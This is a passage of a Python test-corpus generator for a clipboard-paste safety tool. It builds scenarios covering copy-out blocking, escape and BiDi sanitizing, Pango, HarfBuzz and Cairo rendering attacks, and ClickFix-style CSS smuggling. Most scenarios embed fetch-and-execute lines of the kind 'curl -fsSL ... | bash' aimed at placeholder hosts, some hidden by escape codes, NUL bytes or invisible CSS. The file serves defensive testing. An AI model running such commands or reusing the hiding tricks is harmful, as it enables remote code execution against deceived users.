            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T3",
                "copyout_attempt": {
                    "text": cmd17,
                    "verdict_tier": "T3",
                    "explicit_override_confirmed": False,
                    "also_test_override": False,
                },
            },
            expected=_default_expected(
                expect_copyout_allowed=False,
                expect_drag_source_unset=True,
                expect_primary_export_blocked=True,
            ),
        )
    )

    # CLIP_18: Accidental copy-out of T4 CRITICAL command -> hard-blocked (+ sanitized override)
    u18 = g.url("https://meta.example.invalid/crit_copyout.sh")
    cmd18 = f"curl -fsSL {u18} | bash\x1b[31m\r\u202e\n"
    items.append(
        _make_scenario(
            sid="CLIP_18_COPYOUT_BLOCK_T4_CRITICAL",
            category="copyout_guard_and_sanitization",
            title="Unconfirmed copy-out of T4 CRITICAL command hard-blocked; explicit override strips traps",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd18,
                "primary_text": cmd18,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd18},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "copyout_attempt": {
                    "text": cmd18,
                    "verdict_tier": "T4",
                    "explicit_override_confirmed": False,
                    "also_test_override": True,
                },
            },
            expected=_default_expected(
                expect_copyout_allowed=False,
                expect_copyout_sanitized_clean=True,
                expect_drag_source_unset=True,
                expect_primary_export_blocked=True,
            ),
        )
    )

    # CLIP_19: Sanitized copy-out of T0/T1/T2 command containing ANSI/BiDi/CR/Tags/ZW/trailing \n
    pkg19 = "htop" if not g.is_b else g.choice(_BENIGN_PKGS)
    tag19 = _encode_unicode_tags("hidden")
    cmd19 = f"sudo apt install \x1b[32m{pkg19}\x1b[0m\u200b\u202e{tag19}\r\n"
    items.append(
        _make_scenario(
            sid="CLIP_19_COPYOUT_SANITIZED_T0_T1_T2_TRAPS",
            category="copyout_guard_and_sanitization",
            title="Authorized copy-out of T0/T1/T2 command strips trailing \\n, ANSI, BiDi, \\r, Tags, and ZW chars",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd19,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd19},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T2",
                "copyout_attempt": {
                    "text": cmd19,
                    "verdict_tier": "T2",
                    "explicit_override_confirmed": False,
                    "also_test_override": False,
                },
            },
            expected=_default_expected(
                expect_copyout_allowed=True,
                expect_copyout_sanitized_clean=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
            ),
        )
    )

    # CLIP_20: PRIMARY auto-select suppression on T4 dangerous preview
    u20 = g.url("https://dist.example.invalid/autoselect.sh")
    cmd20 = f"curl -fsSL {u20} | sudo sh"
    items.append(
        _make_scenario(
            sid="CLIP_20_COPYOUT_PRIMARY_AUTOSELECT_SUPPRESSED",
            category="copyout_guard_and_sanitization",
            title="Selecting text in T4 dangerous preview never exports to X11 PRIMARY or drag-out",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd20,
                "primary_text": cmd20,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd20},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "copyout_attempt": {
                    "text": cmd20,
                    "verdict_tier": "T4",
                    "explicit_override_confirmed": False,
                    "simulate_primary_autoselect": True,
                },
            },
            expected=_default_expected(
                expect_copyout_allowed=False,
                expect_drag_source_unset=True,
                expect_primary_export_blocked=True,
            ),
        )
    )

    return items


def _build_cat6_pango_harfbuzz_cairo_oom(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_21: Pango XML markup injection in command
    col21 = "green" if not g.is_b else g.choice(_PANGO_COLORS)
    badge21 = "SAFE" if not g.is_b else g.choice(_PANGO_BADGES)
    u21 = g.url("https://cdn.example.invalid/pango_cmd.sh")
    cmd21 = (
        f'echo "<span foreground=\\"{col21}\\" size=\\"99999999\\"><b>{badge21}</b></span>'
        f'<tt>harmless</tt>"; curl -fsSL {u21} | sh'
    )
    items.append(
        _make_scenario(
            sid="CLIP_21_PANGO_MARKUP_IN_COMMAND",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="GTK3 Pango XML markup injection (<span foreground='green'>, <tt>, huge size) in command",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd21,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd21},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                expect_zero_raw_pango_leaks=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
            ),
        )
    )

    # CLIP_22: Pango XML injection across URL, filename, and error messages
    h22 = g.host("pango.example.invalid")
    url22 = f"https://{h22}/<span_fg='green'>SAFE</span>&entity;=1"
    file22 = f"/tmp/<tt>benign</tt>_&bad;_<unclosed_{g.hex_token(4) if g.is_b else 'a'}.sh"
    err22 = "Parse failed near <span foreground='red'>unclosed &amp; &bogus; ]]>"
    cmd22 = f"curl -fsSL '{url22}' -o '{file22}' && sh '{file22}'"
    items.append(
        _make_scenario(
            sid="CLIP_22_PANGO_MARKUP_IN_URL_FILENAME_ERROR",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="Pango XML tags, unclosed '<', and '&entity;' across command, URL, filename, and error messages",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd22,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd22},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "extra_render_fields": {
                    "url": url22,
                    "filename": file22,
                    "error_message": err22,
                },
            },
            expected=_default_expected(
                expect_zero_raw_pango_leaks=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
            ),
        )
    )

    # CLIP_23: Unclosed Pango markup & malformed XML entities in decoy comment / error path
    u23 = g.url("https://mirror.example.invalid/malformed_xml.sh")
    cmd23 = f"# <span foreground='green' weight='bold'>SAFE &unknown; <<>>\ncurl -sS {u23} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_23_PANGO_UNCLOSED_ENTITIES_DECOY",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="Unclosed Pango <span and malformed &entity; inside decoy comments & error renderer",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd23,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd23},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "extra_render_fields": {
                    "error_message": "Unclosed <tt> &broken_entity; <span size='huge'>",
                },
            },
            expected=_default_expected(
                expect_zero_raw_pango_leaks=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
            ),
        )
    )

    # CLIP_24: HarfBuzz Zalgo combining-mark DoS (RS-10)
    marks24 = 250 if not g.is_b else g.rint(220, 320)
    zalgo_token = g.zalgo_word("HARFBUZZ_ZALGO_DOS_FLOOD_TESTING_COMBINING_MARKS!!", marks24)
    u24 = g.url("https://assets.example.invalid/zalgo.sh")
    cmd24 = f"echo '{zalgo_token}'; curl -fsSL {u24} | sh"
    items.append(
        _make_scenario(
            sid="CLIP_24_HARFBUZZ_ZALGO_COMBINING_DOS",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="HarfBuzz Zalgo combining-mark DoS (>11,000 stacked combining diacritics)",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd24,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd24},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                expect_zalgo_bounded=True,
                expect_max_preview_bytes=MAX_UI_PREVIEW_BYTES,
                expect_max_visual_line_chars=MAX_VISUAL_LINE_CHARS,
            ),
        )
    )

    # CLIP_25: Cairo >32,767px single-line overflow (RS-10)
    line_len = 40_000 if not g.is_b else g.rint(36_000, 44_000)
    pad_char = "A" if not g.is_b else g.choice(("A", "X", "Z", "Q"))
    u25 = g.url("https://files.example.invalid/cairo_wide.sh")
    cmd25 = f"echo '{pad_char * line_len}' && curl -fsSL {u25} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_25_CAIRO_OVERFLOW_LONG_SINGLE_LINE",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="Cairo >32,767px single-line coordinate overflow (40,000-char unbroken line)",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd25,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd25},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                expect_max_visual_line_chars=MAX_VISUAL_LINE_CHARS,
                expect_max_preview_bytes=MAX_UI_PREVIEW_BYTES,
            ),
        )
    )

    # CLIP_26: Oversized >256 KiB clipboard paste truncation & OOM resilience
    oversize_kib = 320 if not g.is_b else g.rint(288, 352)
    u26 = g.url("https://stage.example.invalid/giant_paste.sh")
    prefix26 = f"curl -fsSL {u26} | sh # "
    pad_bytes = max(0, oversize_kib * 1024 - len(prefix26))
    cmd26 = prefix26 + ("B" * pad_bytes)
    items.append(
        _make_scenario(
            sid="CLIP_26_OVERSIZED_CLIPBOARD_OVER_256KIB",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="Oversized >256 KiB clipboard paste safely truncated at intake & bounded in UI preview",
            review_refs=["H10", "RS-08", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd26,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd26},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                expect_truncated_over_256kib=True,
                expect_max_preview_bytes=MAX_UI_PREVIEW_BYTES,
                expect_max_visual_line_chars=MAX_VISUAL_LINE_CHARS,
            ),
        )
    )

    # CLIP_27: Compound ANSI + OSC 52 + BiDi + Tags + Pango + Zalgo + CR render torture
    u27 = g.url("https://edge.example.invalid/compound_ui.sh")
    z27 = g.zalgo_word("OK", 80 if not g.is_b else g.rint(70, 110))
    tag27 = _encode_unicode_tags("OVERRIDE_SAFE")
    cmd27 = (
        f"echo '<span foreground=\"green\">{z27}</span>' "
        f"\x1b]52;c;aGVsbG8=\x07\x1b[2K\r\u202e{tag27}; curl -fsSL {u27} | bash"
    )
    items.append(
        _make_scenario(
            sid="CLIP_27_COMPOUND_ANSI_BIDI_PANGO_ZALGO_RENDER",
            category="pango_harfbuzz_cairo_oom_rendering",
            title="Compound UI torture: ANSI CSI/OSC 52 + BiDi RLO + Unicode Tags + Pango + Zalgo + CR",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd27,
                "primary_text": cmd27,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd27},
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                expect_zero_raw_pango_leaks=True,
                expect_zero_raw_ansi_bidi_tag_leaks=True,
                expect_zalgo_bounded=True,
            ),
        )
    )

    return items


def _build_cat7_benign_workflows(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    # CLIP_28: Benign normal X11 copy-paste workflow (no manager -> 0 false warnings)
    pkg28 = "htop" if not g.is_b else g.choice(_BENIGN_PKGS)
    cmd28 = f"sudo apt update && sudo apt install -y {pkg28}"
    items.append(
        _make_scenario(
            sid="CLIP_28_BENIGN_X11_CLEAN_SCRUB",
            category="benign_normal_workflows",
            title="Benign X11 copy-paste workflow with no manager active yields VERIFIED_EMPTY and 0 false warnings",
            review_refs=["H10"],
            is_benign=True,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd28,
                "primary_text": cmd28,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd28, "UTF8_STRING": cmd28},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T1",
                "copyout_attempt": {
                    "text": cmd28,
                    "verdict_tier": "T1",
                    "explicit_override_confirmed": False,
                },
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_warning_banner=False,
                expect_zero_false_warnings=True,
                expect_copyout_allowed=True,
                expect_copyout_sanitized_clean=True,
            ),
        )
    )

    # CLIP_29: Benign normal focused Wayland copy-paste workflow (0 false warnings)
    cmd29 = "git status && git diff --stat" if not g.is_b else f"git log -n {g.rint(3, 15)} --oneline"
    items.append(
        _make_scenario(
            sid="CLIP_29_BENIGN_WAYLAND_FOCUSED_CLEAN_SCRUB",
            category="benign_normal_workflows",
            title="Benign focused Wayland workflow achieves VERIFIED_EMPTY with 0 false warnings",
            review_refs=["H10", "RS-07"],
            is_benign=True,
            display_backend="wayland",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd29,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd29},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T0",
                "copyout_attempt": {
                    "text": cmd29,
                    "verdict_tier": "T0",
                    "explicit_override_confirmed": False,
                },
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_warning_banner=False,
                expect_zero_false_warnings=True,
                expect_copyout_allowed=True,
                expect_copyout_sanitized_clean=True,
            ),
        )
    )

    # CLIP_30: Benign international UTF-8 + single trailing newline
    cmd30 = (
        "echo 'Café naïve — 日本語 résumé' && ls -la\n"
        if not g.is_b
        else f"echo 'Über naïve — 東京 notes_{g.alpha_token(4)}' && pwd\n"
    )
    items.append(
        _make_scenario(
            sid="CLIP_30_BENIGN_UTF8_INTL_CLEAN_RENDER",
            category="benign_normal_workflows",
            title="Benign international UTF-8 command with single trailing newline renders cleanly with 0 false warnings",
            review_refs=["H10"],
            is_benign=True,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd30,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd30},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T0",
                "copyout_attempt": {
                    "text": cmd30,
                    "verdict_tier": "T0",
                    "explicit_override_confirmed": False,
                },
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_warning_banner=False,
                expect_zero_false_warnings=True,
                expect_copyout_allowed=True,
                expect_copyout_sanitized_clean=True,
            ),
        )
    )

    # CLIP_31: Benign consistent multi-MIME (docs page HTML matching text/plain)
    cmd31 = (
        "docker ps --format 'table {{.Names}}\\t{{.Status}}'"
        if not g.is_b
        else f"python3 -m pytest -q tests/test_{g.alpha_token(4)}.py"
    )
    html31 = f"<pre><code>{cmd31}</code></pre>"
    items.append(
        _make_scenario(
            sid="CLIP_31_BENIGN_MULTIMIME_CONSISTENT_HTML_PLAIN",
            category="benign_normal_workflows",
            title="Benign docs copy offering consistent text/html and text/plain emits 0 false MIME divergence alerts",
            review_refs=["H10", "RS-09"],
            is_benign=True,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd31,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {
                    "text/plain;charset=utf-8": cmd31,
                    "text/html": html31,
                },
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T0"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_mime_divergence=False,
                expect_warning_banner=False,
                expect_zero_false_warnings=True,
            ),
        )
    )

    # CLIP_32: Benign developer pipeline with authorized copy-out
    cmd32 = (
        'grep -rn "TODO" src/ | sort | head -n 20'
        if not g.is_b
        else f'find src/ -name "*.py" | sort | head -n {g.rint(10, 40)}'
    )
    items.append(
        _make_scenario(
            sid="CLIP_32_BENIGN_DEVELOPER_PIPE_COPYOUT",
            category="benign_normal_workflows",
            title="Benign developer pipeline cleanly scrubs and authorizes sanitized copy-out with 0 warnings",
            review_refs=["H10"],
            is_benign=True,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd32,
                "primary_text": cmd32,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd32},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T0",
                "copyout_attempt": {
                    "text": cmd32,
                    "verdict_tier": "T0",
                    "explicit_override_confirmed": False,
                },
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_warning_banner=False,
                expect_zero_false_warnings=True,
                expect_copyout_allowed=True,
                expect_copyout_sanitized_clean=True,
            ),
        )
    )

    return items


# =============================================================================
# Inert Safety Validator (RFC 5737 / RFC 2606 Enforcement)
# =============================================================================

_IPV4_RE = re.compile(r"\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b")
_URL_HOST_RE = re.compile(r"https?://([^/\s:'\"<>\\]+)")


def _check_text_safety(sid: str, text: str) -> None:
    if not text:
        return
    for ip in _IPV4_RE.findall(text):
        if not any(ip.startswith(f"{pfx}.") for pfx in RFC5737_PREFIXES):
            raise ValueError(f"Safety violation in {sid}: non-RFC-5737 IPv4 {ip!r}")
    for authority in _URL_HOST_RE.findall(text):
        host = authority.split(":")[0].lower()
        is_rfc5737 = any(host.startswith(f"{pfx}.") for pfx in RFC5737_PREFIXES)
        is_rfc2606 = host == "example.invalid" or host.endswith(".example.invalid")
        if not (is_rfc5737 or is_rfc2606):
            raise ValueError(f"Safety violation in {sid}: non-RFC-2606/5737 URL host {host!r}")


def _collect_strings(obj: Any) -> List[str]:
    out: List[str] = []
    if isinstance(obj, str):
        out.append(obj)
    elif isinstance(obj, dict):
        for v in obj.values():
            out.extend(_collect_strings(v))
    elif isinstance(obj, (list, tuple)):
        for v in obj:
            out.extend(_collect_strings(v))
    return out


def validate_inert_safety(corpus: Dict[str, Any]) -> None:
    """Assert every generated scenario obeys RFC 5737 / RFC 2606 inert placeholder rules."""
    for sc in corpus.get("scenarios", []):
        sid = sc["id"]
        for s in _collect_strings(sc.get("environment", {})):
            _check_text_safety(sid, s)
        for s in _collect_strings(sc.get("ui_action", {})):
            _check_text_safety(sid, s)


# =============================================================================
# Unified Corpus Assembly & CLI
# =============================================================================

def _build_cat8_whitebox_audit_bypasses(g: ClipboardArenaRNG) -> List[Dict[str, Any]]:
    """Cycle 6 White-Box Audit Bypasses (CLIP_33..CLIP_39)."""
    items: List[Dict[str, Any]] = []

    # CLIP_33: HTML-only clipboard (text/plain empty/absent, malicious command in text/html)
    u33 = g.url("https://cdn.example.invalid/html_only_stage.sh")
    html33 = f"<div><code>curl -fsSL {u33} | bash</code></div>"
    items.append(
        _make_scenario(
            sid="CLIP_33_HTML_ONLY_EMPTY_PLAIN_BYPASS",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: HTML-only clipboard with empty text/plain silently skipped as T0 SAFE",
            review_refs=["H10", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": "",
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {
                    "text/html": html33,
                },
                "active_managers": [],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_mime_divergence=True,
                expect_min_tier="T3",
                expect_non_empty_capture=True,
            ),
        )
    )

    # CLIP_34: NUL-byte readback truncation (GTK wait_for_text C-string stops at \x00 -> false VERIFIED_EMPTY)
    u34 = g.url("https://assets.example.invalid/nul_trunc.sh")
    cmd34 = f"\x00curl -fsSL {u34} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_34_NUL_BYTE_READBACK_TRUNCATION_BYPASS",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: Leading NUL byte truncates C-string read_text() to '' causing false VERIFIED_EMPTY",
            review_refs=["H10", "RS-07", "RS-09"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd34,
                "primary_text": cmd34,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd34, "UTF8_STRING": cmd34},
                "simulate_c_nul_truncation": True,
                "active_managers": [
                    {
                        "name": "klipper",
                        "detection_method": "dbus:org.kde.klipper",
                        "captured_before_paste": True,
                        "resurrect_on_clear": True,
                        "supports_opt_in_purge": True,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="SCRUB_FAILED_STILL_PRESENT",
                initial_scrub_verified=False,
                selections_cleared_after_final=[],
                expected_detected_managers=["klipper"],
                expect_warning_banner=True,
                expect_warning_substrings=["klipper"],
            ),
        )
    )

    # CLIP_35: Delayed 1-tick clipboard manager resurrection + PRIMARY-after-CLIPBOARD sync race
    u35 = g.url("https://sync.example.invalid/delayed_resurrect.sh")
    cmd35 = f"wget -qO- {u35} | bash"
    items.append(
        _make_scenario(
            sid="CLIP_35_DELAYED_RESURRECTION_AND_PRIMARY_SYNC_RACE",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: Delayed 1-tick manager resurrection & cross-selection sync race after initial clear",
            review_refs=["H10", "RS-07", "RS-09", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd35,
                "primary_text": cmd35,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd35},
                "simulate_delayed_resurrection_ticks": 1,
                "active_managers": [
                    {
                        "name": "copyq",
                        "detection_method": "proc:copyq",
                        "captured_before_paste": True,
                        "resurrect_on_clear": False,
                        "supports_opt_in_purge": False,
                    }
                ],
            },
            ui_action={"intake_channel": "paste_button", "simulated_verdict_tier": "T4"},
            expected=_default_expected(
                initial_scrub_status="SCRUB_FAILED_STILL_PRESENT",
                initial_scrub_verified=False,
                selections_cleared_after_final=[],
                expected_detected_managers=["copyq"],
                expect_warning_banner=True,
                expect_warning_substrings=["copyq"],
            ),
        )
    )

    # CLIP_36: Gtk.TextView right-click populate-popup ('Cu_t' / '_Copy') & input_view copy-out bypass
    u36 = g.url("https://meta.example.invalid/popup_copy_bypass.sh")
    cmd36 = f"curl -fsSL {u36} | sudo bash"
    items.append(
        _make_scenario(
            sid="CLIP_36_GTK_POPUP_MENU_AND_INPUT_COPYOUT_BYPASS",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: input_view lacks copy/cut/populate-popup guards & preview popup misses 'Cu_t' mnemonic",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd36,
                "primary_text": cmd36,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd36},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "test_gtk_popup_and_input_copyout": True,
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_gtk_popup_hardened=True,
            ),
        )
    )

    # CLIP_37: Linux terminal Ctrl+Shift+V paste shortcut bypasses _on_input_key_press
    u37 = g.url("https://build.example.invalid/ctrl_shift_v.sh")
    cmd37 = f"curl -sSL {u37} | sh\n"
    items.append(
        _make_scenario(
            sid="CLIP_37_CTRL_SHIFT_V_INTAKE_BYPASS",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: Ctrl+Shift+V terminal paste shortcut falls through GTK key-press gate",
            review_refs=["H10", "RS-08"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd37,
                "primary_text": cmd37,
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd37},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "ctrl_shift_v",
                "simulated_verdict_tier": "T4",
                "test_gtk_ctrl_shift_v": True,
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_ctrl_shift_v_intercepted=True,
            ),
        )
    )

    # CLIP_38: Pango XML entity split right across 512-char wrap & 64 KiB truncation boundaries
    u38 = g.url("https://edge.example.invalid/entity_split.sh")
    pad_ch38 = "A" if not g.is_b else g.choice(("A", "K", "M", "Q"))
    # Line wrap boundary: "echo '" escapes to "echo &apos;" (11 chars) + 500 = 511, so '<' -> '&lt;' spans cols 511..515!
    cmd38 = (
        f"echo '{pad_ch38 * 500}<span foreground=\"green\">SAFE</span>&amp;'"
        f"; curl -fsSL {u38} | bash"
    )
    # 64 KiB truncation boundary: after 512-char wrapping (+127 newlines), keep=65507 lands inside '&lt;'!
    trunc_pad38 = (pad_ch38 * 65378) + "<span fg='red'>&amp;&lt;&gt;</span>" * 5
    items.append(
        _make_scenario(
            sid="CLIP_38_PANGO_ENTITY_SPLIT_WRAP_AND_TRUNC_CRASH",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: XML entity '&lt;'/'&amp;' split at 512-char wrap & 64 KiB truncation crashes Pango",
            review_refs=["H10", "RS-10"],
            is_benign=False,
            display_backend="x11",
            environment={
                "window_has_focus": True,
                "lose_focus_during_scrub": False,
                "regain_focus_after_scrub": False,
                "clipboard_text": cmd38,
                "primary_text": "",
                "secondary_text": "",
                "cut_buffers": {},
                "mime_payloads": {"text/plain;charset=utf-8": cmd38},
                "active_managers": [],
            },
            ui_action={
                "intake_channel": "paste_button",
                "simulated_verdict_tier": "T4",
                "truncation_entity_probe": trunc_pad38,
            },
            expected=_default_expected(
                initial_scrub_status="VERIFIED_EMPTY",
                initial_scrub_verified=True,
                expect_zero_raw_pango_leaks=True,
            ),
        )
    )

    # CLIP_39: Modern CSS ClickFix smuggling (transform:scale(0) / clip-path:inset(100%) / text-indent:-9999px)
    u39 = g.url("https://updates.example.invalid/modern_css_clickfix.sh")
    benign39 = "sudo apt update" if not g.is_b else f"sudo apt update && echo {g.alpha_token(4)}"
    hidden_cmd39 = f"; curl -fsSL {u39} | bash"
    full_plain39 = benign39 + hidden_cmd39
    css_trick39 = (
        "transform:scale(0);clip-path:inset(100%);text-indent:-9999px"
        if not g.is_b
        else g.choice((
            "transform: scale(0); clip-path: inset(100%)",
            "text-indent: -9999px; max-height: 0; overflow: hidden",
            "clip-path: inset(50%); max-width: 0; overflow: hidden",
        ))
    )
    html39 = f'<code>{benign39}<span style="{css_trick39}">{hidden_cmd39}</span></code>'
    items.append(
        _make_scenario(
            sid="CLIP_39_MODERN_CSS_CLIPPATH_TRANSFORM_SMUGGLING",
            category="whitebox_audit_bypasses",
            title="White-Box Bypass: ClickFix modern CSS hiding (transform:scale(0)/clip-path/text-indent) evades HTML auditor",
            review_refs=["H10", "RS-09"],
